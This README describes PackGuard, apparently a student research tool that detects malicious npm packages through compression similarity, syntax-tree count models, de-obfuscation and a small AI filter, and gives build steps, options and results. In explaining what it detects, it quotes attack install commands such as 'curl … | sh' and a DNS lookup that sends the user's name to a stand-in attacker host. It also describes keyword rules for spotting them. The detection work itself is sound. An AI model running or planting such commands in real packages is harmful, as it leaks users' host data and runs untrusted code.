# PackGuard

**Lightweight two-stage detection of malicious npm packages using compression similarity and a small AI filter.**

> ⚠️ **Research project in progress** (ISEF, Computer Science & Software). Results, interfaces and settings may change between versions. No results are reported here until evaluation is complete.

---

## Why PackGuard?

npm is the backbone of modern web development: nearly every website, web app and JavaScript tool is built from packages downloaded through it. Attackers regularly slip malicious packages into the registry, and a single bad package can spread into thousands of projects.

Existing detectors force a trade-off:

- **Rule-based scanners** are lightweight but miss disguised (obfuscated) malware.
- **Machine-learning detectors** catch more but need powerful hardware and constant retraining.

PackGuard tests whether we can have both: accurate detection that runs on an ordinary computer.

## How it works

```mermaid
flowchart LR
    A[npm package] --> B[Unpack & split files<br/>fixed or content-defined chunks<br/>+ package.json install scripts]
    B --> C[Stage 1: Compression scanner<br/>NCD vs. known malware and benign code<br/>raw + normalised views]
    B --> E[Stage 2: AI model<br/>fine-tuned ModernBERT]
    C --> G{What do both say?}
    E --> G
    G -->|both flag it| F[Malicious]
    G -->|only one flags it| H[Flagged]
    G -->|neither flags it| D[Harmless]
```

In the app both stages judge every package. The command line runs them one after the other, and `stage2_filter.py --reports` still reads only what stage 1 flagged.

**Stage 1 – Compression scanner (C).** Malicious code tends to share hidden patterns with known malware, even when disguised. PackGuard measures this with **Normalized Compression Distance (NCD)**: two files that compress much better *together* than *separately* are similar.

```
NCD(x, y) = (C(xy) − min(C(x), C(y))) / max(C(x), C(y))
```

Values near 0 mean very similar; near 1 means unrelated. Each package is scored by its most suspicious file or chunk. In the known mode a chunk only counts when it is closer to malware than to a large set of benign npm code by a margin, so copied libraries and generic code do not raise alarms.

**Stage 2 – AI model (Python → ONNX).** A pretrained, code-aware model (ModernBERT) judges the same code in its own way. It was built to clear the false alarms of stage 1; since 2026-12-30 the app puts every package to it, so that it can also find what stage 1 misses. A hierarchical design lets it read whole packages, guided by the suspicious regions found in stage 1. The trained model is exported to ONNX, quantized to 8-bit and runs on a standard CPU through the ONNX Runtime C API, inside the same C scanner.

## Repository structure

```
PackGuard/
├── src/                        # C scanner (stage 1; stage 2 ONNX inference planned)
│   ├── main.c                  # Command line: load references once, scan each package
│   ├── scanner.c / .h          # Reference set, cached C(x), parallel NCD scoring
│   ├── prefilter.c / .h        # LZJD digests and inverted index: picks the references worth an NCD
│   ├── compresser.c / .h       # Raw LZMA2 compressed sizes via liblzma
│   ├── chunker.c / .h          # Per-file split: fixed 8 KB windows or content-defined chunks
│   ├── normalise.c / .h        # Normalised JavaScript view and encoded-payload decoding
│   ├── jslex.c / .h            # JavaScript tokens for the parser
│   ├── jsparse.c / .h          # Error-tolerant JavaScript parser: syntax tree with ESTree node kinds
│   ├── ast_view.c / .h         # AST view: the syntax tree written in one standard form
│   ├── clean*.c / .h           # De-obfuscator: takes the work of javascript-obfuscator off a file
│   ├── jsscope.c / .h          # Which declaration each name in the syntax tree belongs to
│   ├── jsconst.c / .h          # Constant JavaScript values: strings, numbers and their arithmetic
│   ├── count_model.c / .h      # Count model: how likely the syntax tree is in malware and in harmless code
│   ├── grammar.c / .h          # Joins pieces of the syntax tree that often stand together into code shapes
│   ├── shape_text.c / .h       # A code shape as text close to JavaScript
│   ├── platform_names.c / .h   # Names and strings that the platform fixes and that stay visible in the views
│   ├── platform_names_data.c   # Those names, read from Node and the browser by experiment v20
│   ├── word_points.c / .h      # Points for telling words: how much more often malware uses each
│   ├── light.c / .h            # Light mode: judges packages with two model files, without references
│   ├── light_build.c / .h      # Makes those files, measures their limits, adds files up
│   ├── model_file.c, side_file.c, byte_io.c  # The model files themselves
│   ├── behaviour.c / .h        # Behaviour maps: what a package does and whose result goes into what
│   ├── facts.c / .h            # Facts about a package from package.json, file names and sizes
│   ├── rules.c, pattern.c      # Rules in the style of YARA, and the engine that finds their patterns
│   ├── rule_tool.c / .h        # packguard rules: show, change and try rules
│   ├── package_text.c / .h     # Everything that is read of one package for light mode
│   ├── manifest.c / .h         # Install scripts (preinstall, install, postinstall) from package.json
│   ├── commands.c / .h         # What each command of an install script starts
│   ├── jsloads.c / .h          # Which files of its own package a JavaScript file loads
│   ├── trace.c / .h            # Follows install scripts to the files and commands they start
│   ├── archive.c / .h          # Files of zips and npm package files, in folder-walk order, in memory
│   ├── zip.c, tgz.c            # Zip (classic encryption) and tar/gzip readers
│   ├── inflate.c / .h          # Deflate and CRC-32
│   ├── jobs.c / .h             # The JSON lines of --jobs
│   ├── message.c / .h          # Error messages and loading progress
│   ├── report.c / .h           # JSON output per package
│   ├── platform.c / .h         # Threads, directory walk, clock, replacing a file safely (POSIX and Win32)
│   ├── keyed_hash.c / .h       # Hashes with a random key, so that a package cannot make its names collide
│   ├── packguard.manifest      # Windows: UTF-8 code page, long paths
│   └── ai_filter.c / .h        # Stage 2 inference in C (planned; the CLI runs the Python filter)
├── training/
│   └── finetune_packguard.py   # Stage 2 fine-tuning (Hugging Face), planned
├── stage 2 LLM Model/          # Stage 2: ModernBERT fine-tuning, 8-bit ONNX export, installer, filter CLI
│   ├── v1/                     # Baseline training and export scripts
│   └── v2/                     # Recommended model, installer and stage2_filter.py
├── frontend/                   # The Windows app (Rust, GPUI): runs the C scanner and stage 2, with installer
├── models/packguard.model      # The counts of the count models that known mode uses, read when the scanner starts
├── models/light-*.model        # The malware file and the harmless file of light mode
├── rules/light.txt             # The rules of light mode as text
├── data/v1/malware_js_*.zip    # v1 malware set, 16 encrypted zips, see dataset_index.md
├── data/v2/malware_js_*.zip    # v2 malware set (install scripts, tuned ratio), 16 encrypted zips
├── tests/                      # Test inputs and outputs, one folder per function
├── experiments/v1/             # v1 detailed test: scripts, results, analysis
├── experiments/v2/             # v2 dataset builder and examples-per-family ratio experiment
├── experiments/v3/             # v3 stage-1 accuracy: tiny chunks, boilerplate, script threshold
├── experiments/v4/             # v4 renamed/mangled benchmark: T1-T4 transforms, results
├── experiments/v5/             # v5 two-mode design: known v4c2 mode and new-campaign mode
├── experiments/v6/             # v6 known mode: benign veto, payload files, repeat collapsing
├── test-sets/                  # Large known/new mode test sets: generators, manifests, server harness
├── docs/                       # Running guide, folder layout, design notes and suggestions
├── scripts/build-windows.ps1   # Native Windows build (zig + static liblzma)
├── Makefile                    # Linux/macOS build
└── README.md
```

## Requirements

| Component | Version |
|---|---|
| C compiler | C17: GCC 11+ or Clang 14+ |
| GNU Make | 4.x |
| Windows native build | zig 0.16+, CMake 3.20+, GNU Make (e.g. `winget install zig.zig Kitware.CMake ezwinports.make`) |
| liblzma (xz) | 5.4.x or a recent 5.8.x — **never 5.6.0 or 5.6.1** (CVE-2024-3094 backdoor) |
| ONNX Runtime | 1.20+ (C API, prebuilt release) |
| Python | 3.10+ |
| Python packages | `transformers`, `datasets`, `torch`, `scikit-learn`, `pandas`, `optimum` |
| GPU | Only for training (e.g. free Google Colab T4). Detection runs on CPU. |

## Getting started

> **First time here?** [`docs/running-guide.md`](docs/running-guide.md) walks through the whole
> setup in order: tools, scanner build, reference sets, Rust CLI, stage 2, a first scan and the
> output. The steps below are the short version of the same path.

### 1. Install a C toolchain and liblzma

```bash
# Linux (Debian/Ubuntu)
sudo apt install build-essential pkg-config liblzma-dev
# macOS
xcode-select --install
brew install xz pkg-config
```

On Windows, either use WSL and follow the Linux commands, or build natively (step 3b).

Check the installed liblzma version is not 5.6.0 or 5.6.1:

```bash
xz --version
```

### 2. Install ONNX Runtime (C API)

Download the prebuilt package for your platform from <https://github.com/microsoft/onnxruntime/releases> (e.g. `onnxruntime-linux-x64-<version>.tgz`) and extract it, e.g. to `/opt/onnxruntime`. On macOS, `brew install onnxruntime` also works.

### 3. Build the scanner

```bash
make ONNXRUNTIME_ROOT=/opt/onnxruntime   # produces build/packguard
make clean                               # removes build output
```

For a single self-contained binary, link liblzma statically (`liblzma.a`); it is small and has no further dependencies. The Makefile already does this.

### 3b. Or build natively on Windows

```powershell
.\scripts\build-windows.ps1          # produces build\packguard.exe
.\scripts\build-windows.ps1 -Clean   # rebuilds liblzma too
```

The script downloads the xz 5.8.3 source, checks its pinned SHA-256 (the release is signed by Lasse Collin, key `3690 C240 CE51 B467 0D30 AD1C 38EE 757D 6918 4620`), builds a static liblzma with zig and links a single `packguard.exe` that uses Win32 threads on every logical processor. It gives byte-identical reports to the Linux build. Malware must still be handled only inside WSL, so on Windows scan only benign code.

### 4. Or build with Docker

```bash
docker build -t packguard .
docker run --rm --network none -v "$PWD/refs:/refs:ro" -v "$PWD/samples:/work:ro" packguard /refs /work/<package>
```

`--network none` and read-only mounts keep samples isolated.

### Run a scan

```bash
build/packguard [--mode known|new] [-j threads] [-p candidates] [-m bytes] [-M bytes] [-b 0|1] \
                [-c 0|1|2] [-n 0|1] [-e 0|1|2] [-x 0|1] [-t threshold] [-s script_threshold] \
                [-u norm_threshold] [-B benign_dir] [-q candidates] [-g margin] [-G norm_margin] \
                [-k groups] [-C calibration.json] [-a ast_threshold] [--clean off|only|both] \
                [--script-rule 0|1] [--count-model 0|1] [--grammar 0|1] [--trace 0|1] [--script-model 0|1] \
                [--fixed-names 0|1] [--word-points 0|1] \
                [--ref-zip path]... [--benign-zip path]... [--zip-password text] \
                [-o report.json | -d report_dir | --jobs] <reference_dir> <package_path>...
build/packguard calibrate [-B benign_dir] [--sample n] [--seed s] [--recall-tolerance points] \
                [--ast 0|1] [--alarm-tolerance points] [-j threads] [--packages file.csv] \
                [--clean off|only|both] [--fixed-names 0|1] [--ref-zip path]... [--benign-zip path]... \
                [--zip-password text] [-o calibration.json] <reference_dir>
build/packguard clean <file>
build/packguard scan --mode light [--model malware.model --model harmless.model] \
                [--false-alarms percent] [--all-code] [-j threads] \
                [-o report.json | -d report_dir | --jobs] <package_path>...
build/packguard light ...    # makes the two files of light mode, see "Light mode" below
build/packguard rules ...    # shows, changes and tries the rules in a malware file
```

| Option | Meaning |
|---|---|
| `--mode` | `light` (v21): judges with two model files and no references, see [Light mode](#light-mode); of the options below only `-j`, `-o`, `-d` and `--jobs` apply to it. With `--all-code` the report of every package holds its code, not only that of a flagged one, so that stage 2 can read every package. `known` (v6): raw + normalised views, CDC on the normalised view, payload files and repeat collapsing, thresholds 0.70 raw / 0.65 normalised / 0.50 install scripts and, with `-B`, benign margins 0.10 / 0.07 and benign prefilter `-q 64`, and normalised chunks under 256 bytes left out (`-M 256`, since v11). `new`: raw NCD plus behavioural primitives, no normalised view, at 0.50. Options after `--mode` override it. |
| `-j` | Worker threads, started once per run (default: all logical processors) |
| `-p` | LZJD prefilter: run NCD only on this many most similar reference chunks per chunk (default 256; `0` scores every reference, the exact brute-force mode) |
| `-m` | Leave JavaScript chunks shorter than this many bytes out of the package score (default 256; `0` scores every chunk) |
| `-M` | Leave normalised-view chunks shorter than this many bytes out of the verdict and the normalised score (default 0, every chunk; 256 in `--mode known`) |
| `-b` | Drop reference chunks that hold only a compiled module stub (default `1`; `0` keeps every reference chunk) |
| `-c` | Chunking: `0` fixed 8 KB windows, `1` content-defined chunks in both views, `2` content-defined chunks in the normalised view only (default `0`) |
| `-n` | Also score a normalised JavaScript view and report `score_raw`, `score_normalized`, `score_view` and `normalized_match` (default `0`) |
| `-e` | Decode base64 and hex payloads: `0` off, `1` inline in the normalised view (v4), `2` also as payload files of their own in both views (default `1`) |
| `-x` | Drop blocks repeated 3 or more times from the normalised view (default `0`) |
| `-t` | Add each chunk's `threshold` and `flagged`, and the package `flagged`, using this threshold for JavaScript and other file chunks |
| `-s` | With `-t`, the threshold for install-script chunks (default 0.45) |
| `-u` | With `-t`, the threshold for normalised-view chunks (default: `-t`) |
| `-B` | Benign reference directory: a JavaScript or normalised chunk only counts when it is closer to malware than to any benign chunk by the margin |
| `-q` | With `-B`, LZJD prefilter candidates for the benign references (default: `-p`; 64 in `--mode known`) |
| `-g` / `-G` | With `-B`, the margin for raw / normalised chunks (default 0) |
| `-k` | Per chunk of either view, also list the `k` closest reference groups (first folder below `reference_dir`, the code-shape folder in v1; the package name without its version when that folder is `<package>@<version>`) |
| `-C` | Judge chunks by the rule `packguard calibrate` chose and wrote to this file (default: R1, the closest reference alone), and turn the AST view on when the file holds a threshold for it. Warns when the references changed since |
| `-a` | Turn on the AST view and flag its chunks at this threshold (default: off). Needs `--mode known` or `-n 1 -t`; uses the normalised view's margin (`-G`) and minimum length (`-M`). After `-C` it overrides the file's threshold |
| `--clean` | De-obfuscate JavaScript before every view, in the references and the scanned packages: `off` (default), `only` judges the cleaned code, `both` judges the original and the cleaned code and either can flag. Use a calibration file made with the same mode; `-C` warns when it was not |
| `--script-rule` | `1` also flags a package whose install scripts combine network use with reading the host or environment, running a command, encoding or a sensitive path, and adds `primitive_score`, `primitive_flagged` and `primitive_hits` for them (default `0`; `1` in `--mode known` since v16, where `--script-rule 0` after `--mode` turns it off). Needs `--mode known` or `-t`; `--mode new` always does this, and for JavaScript too. See [`experiments/v16/`](experiments/v16/README.md) |
| `--count-model` | `1` also flags a package whose JavaScript is built more like malware than like harmless code, and adds `count_score`, `count_threshold`, `count_flagged` and `count_match` (default `0`; `1` in `--mode known` since v17, where `--count-model 0` after `--mode` turns it off). Needs `--mode known` or `-t`. See [`experiments/v17/`](experiments/v17/README.md) |
| `--grammar` | `1` lets the count model read whole code shapes in place of single pieces, and adds `count_grammar` and, for a package it flags, `count_shapes`: the shapes that weighed most (default `0`, also in `--mode known`: a gain is not proven). Needs `--count-model 1`. See [`experiments/v18/`](experiments/v18/README.md) |
| `--trace` | `1` follows what an install script starts, inside the package and at most 3 steps deep: a JavaScript file under any name is compared and counted like a `.js` file, and the commands of shell files and `npm run` scripts count as install commands. Adds `install_trace` (default `0`; `1` in `--mode known` since v19, where `--trace 0` after `--mode` turns it off). Needs `--mode known` or `-t`. See [`experiments/v19/`](experiments/v19/README.md) |
| `--script-model` | `1` judges install commands by a count model in place of the keyword rule of `--script-rule`, whose answer is then only reported, and adds `script_model` (default `0`; `1` in `--mode known` since v19, where `--script-model 0` after `--mode` turns it off and gives the keyword rule its vote back). Needs `--mode known` or `-t`. See [`experiments/v19/`](experiments/v19/README.md) |
| `--fixed-names` | `1` keeps names readable that Node or the browser fix, such as `execSync` and `hostname`, when the normalised view, the AST view and the count model of JavaScript compare code, and what kind of string stands there: a module, web address, IP address, shell command or path of keys. Adds `"names": "fixed"` (default `0`; `1` in `--mode known` and in `calibrate` since v20, where `--fixed-names 0` turns it off). With `--grammar 1` the count model goes on hiding all names. See [`experiments/v20/`](experiments/v20/README.md) |
| `--word-points` | `1` also flags a package whose JavaScript uses enough telling words, and adds `word_points` with the words and their points (default `0`, also in `--mode known`: it caught 13 packages that everything else misses, and 20 were needed). Needs `--mode known` or `-t`. See [`experiments/v20/`](experiments/v20/README.md) |
| `-o` | Write the report of a single package to a file (default: stdout) |
| `-d` | Write one report per package to `report_dir/<package folder>.json` |
| `--ref-zip` / `--benign-zip` | Read the malware / benign references from this zip file, or from every `.zip` of this folder, in place of `<reference_dir>` / `-B`. Repeatable. Nothing is unpacked to disk, and the reports are the same as from a folder with the same files. See [`docs/folder-layout.md`](docs/folder-layout.md#or-read-the-zips-directly-without-unpacking) |
| `--zip-password` | Password of those zips (default `infected`) |
| `--jobs` | Load the references once, then read one package path per line from standard input until it closes. Every report, and all progress and errors, go to standard output as one JSON object per line ([`src/jobs.h`](src/jobs.h) lists them). The app uses this |

A package path may be a folder, a file, or an npm package as `.tgz`, which is read in memory.

The references are loaded and their C(x) cached once, then every package is scanned in turn, so many packages per run is much faster than one run per package. Byte-identical reference chunks are scored once: v1 has 190,939 chunks but only 69,249 distinct ones, and this never changes a score. Exit status is 0 on success, 1 if any package failed and 2 for a usage error.

**Folder layout.** The scanner does not create these folders; it expects a fixed structure. The malware reference directory uses `<group>/<package>@<version>/<file>`, where `<group>` is any label for the first folder below the reference directory — in the shipped v1 and v2 sets it is the 12-hex-digit code-shape id, one folder per shape — and the benign `-B` directory is flat (`<package>@<version>/<file>`), with every package path being one package root. See [`docs/folder-layout.md`](docs/folder-layout.md) for the three trees, the exact file and folder rules, the shipped group ids and the commands that build them from the shipped zips or the npm corpus.

**Modes.** `--mode known` (v6) is for renamed and mangled known families: `-c 2 -n 1 -e 2 -x 1 -b 1 -t 0.70 -u 0.65 -s 0.50 -g 0.10 -G 0.07 -q 64`, and it needs `-B <benign_dir>` for the benign veto (it warns without it). On the v4 mangling benchmark it flags T1 97.5%, T2 94.2%, T3 94.2% and T4 96.7% of the malware variants and 2.2% of the benign controls (1.3% with `-q 256`, at 700 s instead of 469 s); v5 flagged 35.3% of the benign controls. See [`experiments/v6/`](experiments/v6/README.md). `--mode new` is the new-campaign path: it scores the raw view, adds an install-script/JavaScript behavioural-primitive flag, and does not load the normalised view, at 0.50 ([`experiments/v5/`](experiments/v5/README.md)).

**Calibrate mode.** By default a chunk is judged by its single closest malware reference, so one accidental match is enough to flag it. `packguard calibrate` measures, on the references alone, whether asking for several close groups is better, and writes the answer to `calibration.json` for `-C`. The candidates are R1, R2, R3 and R5 (the k-th closest group is within the threshold) and M2, M3 and M5 (the mean of the k closest is). It holds sampled packages out one at a time: a malware package is scored without any version of its name in the references (recall), a benign one without itself (false alarms). Then it takes the rule with the fewest false alarms among those that lose at most `--recall-tolerance` points of recall against R1; when none does better, the answer is R1. The thresholds and margins are those of `--mode known` and are not tuned. Rerun it whenever the references change. Result on the p100 references: [`experiments/v12/`](experiments/v12/README.md). With `--ast 1` it then also chooses the threshold of the AST view: the one from 0.10 to 0.65 that catches the most malware while adding at most `--alarm-tolerance` points of false alarms (default 1), or off when none helps.

**Benign references.** `-B` loads a second reference set of benign npm code (v6: 5,211 packages, 171 MB of JavaScript, built by `experiments/v6/scripts/build_benign.py`) and scores every chunk against it as well, in both views. A JavaScript or normalised chunk is flagged only when `ncd_malware <= threshold` and `ncd_malware + margin < ncd_benign`; install scripts are judged on their malware distance alone. Malware often ships copies of real libraries and generic stubs, and this two-class rule keeps those from raising alarms. Each chunk in the report adds `benign_ncd` and `benign_match`, and the package adds `benign_vetoed`.

**Payload files.** With `-e 2`, every base64 or hex payload in a JavaScript file (the whole file or a string literal of 16 or more bytes, nested up to two levels, decoding to mostly text, UTF-8 included) is also scored as a file of its own, `<file>#payload<n>`, in the raw and the normalised view. An `eval(Buffer.from("…", "base64"))` wrapper then no longer dilutes the code it hides.

**Repeat collapsing.** With `-x 1`, the normalised view drops every block (cut after each `}` and before each `function`) of 16 or more bytes that occurs 3 or more times in the file, in references and targets alike. Template-generated filler such as inserted dead functions disappears, so padding no longer hides a small malicious file inside a big window. With `-n 1` the report also lists `normalized_chunks`: every normalised chunk with its length, malware and benign distances and verdict.

**The app.** [`frontend/`](frontend/README.md) is a Windows window on top of the C scanner. It scans a project's `node_modules`, package folders or a package from npm by name, shows every package passing two glass gates, one per stage, and explains each verdict. It sets Stage 2 up with one click and runs it on what Stage 1 flags. It holds no detection logic of its own, reads the references from encrypted zips in memory, and never runs package code. It replaces the earlier `packguard-cli` and its terminal interface.

```powershell
.\scripts\build-windows.ps1
python scripts\build_reference_zips.py
.\frontend\scripts\build-installer.ps1    # makes frontend\target\packguard-setup.exe
```

On the command line, Stage 2 runs on a folder of reports: `stage2_filter.py --reports <report_dir>` ([`stage 2 LLM Model/v8/`](stage%202%20LLM%20Model/v8/)).

**Install scripts.** Many malicious packages carry their whole attack in `package.json`, as a `preinstall`, `install` or `postinstall` command (`curl … | sh`, `nslookup $(whoami).attacker.example`). The scanner reads the `package.json` at the package root, keeps only those three commands, one per line, and scores that text like any other file (it appears as `package.json` in the report). A `package.json` deeper in the package is skipped, since npm never runs its scripts. Reference sets keep no `package.json`; they store the same text as `install_scripts.txt`, which the scanner reads whole.

**What install scripts start.** With `--trace 1`, the default in `--mode known`, the scanner follows those commands to what they start, without running anything. A JavaScript file is compared and counted whatever it is called, so `node build.dat` no longer hides it, and the keyword rule reads it together with the local files it loads. The lines of a shell file and of an `npm run` script count as more install commands. Whatever cannot be followed (a file that is not in the package, a Python program) becomes a line in the report and never flags. `install_trace` lists it all: `items` with `name`, `kind` (`js`, `shell`, `script` or `unread`), `from`, `hits` and `flagged` or `reason`. **The keyword rule on started files has no vote** (`"votes": false`): it flagged 99 of 591 harmless packages, because downloading a program in a `postinstall` file is ordinary.

**Count model of install commands.** With `--script-model 1`, the default in `--mode known`, a second count model judges those commands: two tables of which character follows which three in the install commands of malware and of harmless packages (in `models/packguard.model`). `script_model` gives its `score`, `threshold`, `flagged`, the `text` of the best window, and in `keywords` what the keyword rule says, which then has no vote. Of 207 malware packages that Stage 1 misses by distance it catches 185, the keyword rule 173, and it flags 7 instead of 18 of 1,302 harmless ones. **It does not recognise "download and run"** such as `curl … | sh`, which the keyword rule does; `--script-model 0` brings that rule back. See [`experiments/v19/`](experiments/v19/README.md).

**Names that stay visible.** With `--fixed-names 1`, the default in `--mode known` since v20, the views hide only what the author of a package can choose. `require('child_process').exec('curl …' + os.hostname())` becomes `require ("child_process" ).exec ("CMD" +I .hostname ())`, no longer `require (S ).I (S +I .I ())`. The 929 names and 59 modules come from Node and Chrome themselves, not from malware ([`src/platform_names.h`](src/platform_names.h)), and a name counts only where the author has no choice: after a dot, as a key, as an imported name, or as one of 66 globals such as `fetch`. Of strings, only the names of built-in modules are written out; others show at most their kind (`"WEB"`, `"IP"`, `"CMD"`, `"SECRET"`). On 2,000 malware packages with their own name hidden from the references it catches 1,753 instead of 1,717, and it flags 152 instead of 134 of 1,949 harmless ones: **more malware, and more false alarms**, one below the limit set beforehand. On the six test sets it catches the same 1,822 of 1,846 malware packages and flags 44 instead of 34 of 600 harmless ones; on 960 random npm packages it flags 168 instead of 170. `--fixed-names 0` brings the old view back. A `calibration.json` from before v20 was measured with hidden names; a scan that uses it warns, and running `calibrate` again fixes that. See [`experiments/v20/`](experiments/v20/README.md).

**Points for telling words.** `--word-points 1` adds up points for 11 words that malware uses at least 16 times as often as harmless packages, such as `userInfo`, `"dns"` and `execSync` (in `models/packguard.model`): log2 of the two shares, counted once per package and never below 0. The report lists the words found. It is **off by default**, because it caught 13 packages that everything else misses and the limit was 20.

**Tiny chunks.** Short JavaScript files are mostly compiled-TypeScript stubs and other boilerplate; they caused half of the benign false alarms in the v2 test. Chunks under `-m` bytes (default 256) are still scored and still appear in `chunks` with their text and match, but they are marked `"ignored": true` and do not set the package score. Install-script chunks are never ignored, whatever their size. If every chunk of a package is an ignored JavaScript chunk, the largest one sets the score and the report adds `"low_confidence": true`, so every package still has a score for stage 2. Normalised-view chunks under `-M` bytes (256 in `--mode known`) are marked `"ignored": true` in `normalized_chunks` the same way and counted in `ignored_small_norm_chunks`; they never set the verdict or `score_normalized`, and there is no fallback for them, since the raw view still scores the package. In v10 they caused half of the benign false alarms (`experiments/v11/`).

**Boilerplate references.** Compiled packages often contain re-export stubs: `"use strict"`, a TypeScript helper, an `__esModule` marker and `__exportStar(require(...), exports)` lines, with no code of their own. Malware packages carry the same stubs, so a benign package that re-exports a library looks similar. `-b` drops reference chunks that contain nothing else (see `is_boilerplate()` in `src/boilerplate.c`); `-b 0` keeps them for ablation.

**Normalised view.** `-n 1` adds a second view for known malware that has been renamed or reformatted. Comments and whitespace are removed, string literals become `S`, numbers become `N`, and identifiers become `I`, while language keywords and common built-ins stay (and with `--fixed-names 1` the names that Node and the browser fix). Long base64 and hex payloads are decoded with `-e 1`, including a whole file that is one encoded payload. The scanner loads a normalised reference set once and scores each JavaScript file against it; the package score is the lower of the raw and normalised scores. An exact normalised hash gives a byte-identical normalised chunk a distance of 0 without running NCD. The report adds `score_raw`, `score_normalized`, `score_view` and `normalized_match`; v3 reports are unchanged without `-n`.

**AST view.** `-a <threshold>`, or a calibration file with an AST threshold, adds a third view for code whose structure was rewritten, not only its names. Each JavaScript file is parsed into a syntax tree and the tree is written out in one standard form, so that `a && b()` and `if (a) { b(); }`, `x["y"]` and `x.y`, or an arrow function and a `function` give the same stream; the 14 rules and the encoding are in [`src/ast_view.h`](src/ast_view.h). The stream is chunked, compared and judged like the normalised view, next to the other two and never in their place. The parser is PackGuard's own, has no dependency, and marks code it cannot read and carries on. The view is **off by default**, and reports are then unchanged. When it is on, the report adds `score_ast`, `ast_threshold`, `ast_flagged`, `ast_match`, `ignored_small_ast_chunks` and `ast_chunks`; `score` still comes from the raw and normalised views only. On the p100 references `calibrate` chose 0.45: no gain on the test sets (2 more of 600 benign packages flagged), 2 more of 200 known malware packages caught after `terser` or `esbuild`, none after `javascript-obfuscator`, and about a quarter more scan time. See [`experiments/v13/`](experiments/v13/README.md).

**De-obfuscation.** `--clean only` takes the work of `javascript-obfuscator` off every JavaScript file, in the references and in the scanned packages, before any view reads it: string tables (rotated, base64, RC4) are decoded and every string put back, operators and calls come out of lookup objects, and strings cut into pieces, reversed or written as character codes become one string, in every file. A constant string given to `eval` or `Function` is scanned as a file of its own. PackGuard never runs the code; it recognises the patterns and does their arithmetic itself. It removes the tool's functions only when every name and text in them is the tool's own, so that malware cannot hide in what is dropped. `--clean both` judges the original as well, as `<file>` next to `<file>#clean`. `packguard clean <file>` prints the cleaned code. It is **off by default**, and reports are then unchanged; when it is on, the report adds `clean` with the number of files changed, solved and unsolved. On benign code obfuscated with four versions of the tool 99.5% of the strings come back, and 609 of 634 malware packages with a string table are solved. Of 200 benign packages rewritten by the tool 10 are flagged instead of 151; after its high preset, which is not solved, 41 of 100 instead of 49. On the test sets it changes little: 1,799 instead of 1,802 of 1,846 malware packages caught, the same 33 of 600 benign ones flagged. With `only`, a file that cannot be cleaned no longer matches its cleaned copies in the references, which is how the three were lost. See [`experiments/v14/`](experiments/v14/README.md).

**Count model.** `--count-model 1`, the default in `--mode known`, judges JavaScript without looking for a copy. Two tables, counted once from the p100 references and kept in `models/packguard.model`, which lies next to the program, say how often each piece of a syntax tree follows the three before it in malware and in harmless code. Each file is read as a syntax tree in windows of 1,024 pieces, and `count_score` is the number of bits per piece that the malware table saves in the best window. Above `count_threshold` (0.1852) the package is flagged, whatever the distances and the benign references say. Nothing is trained; it is counting and compression. `count_match` names the file and the window. **What it adds is narrow:** on the test sets it catches no malware package that the other checks miss, and flags 34 instead of 33 of 600 benign packages. Its gain is code rewritten by `javascript-obfuscator`: 200 instead of 169 of 200 known malware packages, but harmless packages rewritten by that tool are then flagged too, 200 instead of 162 of 200, and Stage 2 does not correct that: it called all 24 of 24 such packages malicious. With `--clean only` it is 18 of 200 for the tool's default settings. See [`experiments/v17/`](experiments/v17/README.md). These numbers belong to the tables of v17, which read hidden names and are used with `--fixed-names 0`. The default since v20 is a second pair, counted the same way from text with visible names and kept in the same file: windows of 256 pieces and a threshold of 0.6866.

**Grammar.** With `--grammar 1` the count model reads whole code shapes in place of single pieces. 256 rules, learned once from malware and harmless code together and kept in `models/packguard.model`, join pieces of the syntax tree that often stand next to each other, such as `process.I.I`. For a package the model flags, `count_shapes` names the shapes that weighed most, close to code: `I` is any name, `S` a string, `N` a number ([legend](docs/running-guide.md#reading-code-shapes)). They explain the score and have no vote. It is **off by default**, also in `--mode known`, because a gain is not proven: at equal false alarms the model catches 37 instead of 16 of 278 malware packages that Stage 1 misses, but the 95% interval of the difference reaches from −8 to +39. On the test sets the result is the same 1,821 of 1,846, with 36 instead of 34 of 600 harmless packages flagged. See [`experiments/v18/`](experiments/v18/README.md).

**Content-defined chunking.** `-c 1` cuts large files at boundaries chosen by a gear-style rolling hash (2/8/16 KiB minimum/average/maximum) instead of fixed offsets, so an insertion or deleted block does not shift every later boundary. `-c 2` applies that only to the normalised view; `-c 0` is the fixed 8 KiB/4 KiB windows of v3. On the v4 mangling benchmark, CDC on the raw view lost recall on padded samples, while CDC on the normalised view alone added a small gain; see [`experiments/v4/`](experiments/v4/README.md).

**Prefilter.** Comparing every chunk with all 69,249 v1 chunks by NCD takes about 34 s per small package. The scanner therefore first ranks the references with [LZJD](https://arxiv.org/abs/1708.03346) (Raff and Nicholas, 2017), the Lempel-Ziv Jaccard distance: the set of phrases an LZ compressor would build, compared by a bottom-1024 min-hash. It is the same idea as NCD without running the compressor, and takes milliseconds for all of v1. NCD then runs only on the 256 most similar chunks. On the v1 detailed test this is about 160× faster (0.23 s per package) and gave every malicious package exactly its brute-force score; see [`experiments/v1/`](experiments/v1/README.md).

Comparing a chunk's digest with every reference digest still cost more than the 256 compressions that follow it. So the digests are turned into an inverted index at load time: for each digest value, the references that hold it. A chunk then only touches the references that share at least one value with it (v1 has 60.4 million digest values but only 2.1 million distinct ones). The top 256 are picked without sorting the rest. The similarities and their order are exactly what a full comparison gives.

**Threads.** The worker threads are started once per run and reused (a thread pool). Packages are scanned in batches of 64. When a batch has at least as many chunks as threads, each thread takes whole chunks and scores them on its own, so threads never wait for each other inside a chunk. Smaller batches, such as one small package, split each chunk's 256 candidates across all threads in blocks of 16. Both ways give identical reports. A package's `seconds` is its load time plus the time spent on its chunks.

**Speed on the v1 detailed test** (195 packages, WSL, 4 threads; every report identical to the earlier build):

| Build | Load | Scan | Total | Peak memory |
|---|---|---|---|---|
| 1 MiB dictionary, threads started per pass, full LZJD comparison | 41 s | 67 s | 108 s | 1.28 GB |
| 64 KiB dictionary and thread pool | 33 s | 61 s | 94 s | 1.27 GB |
| plus the inverted LZJD index (current) | 43 s | 25 s | 68 s | 1.74 GB |

The index costs about 10 s at load and raises peak memory while it is built; scanning is 2.7× faster.

### Light mode

`--mode light` (v21) needs no malware on your computer. In place of references it reads two **model files** that hold counts, not code:

| File | Holds |
|---|---|
| **Malware file** | How often malware uses each piece of code, which telling words it uses, what whole malware packages do (*behaviour maps*), written **rules**, and the limits |
| **Harmless file** | The same counts and maps for harmless packages. It is the veto: what harmless packages do as well speaks against an alarm |

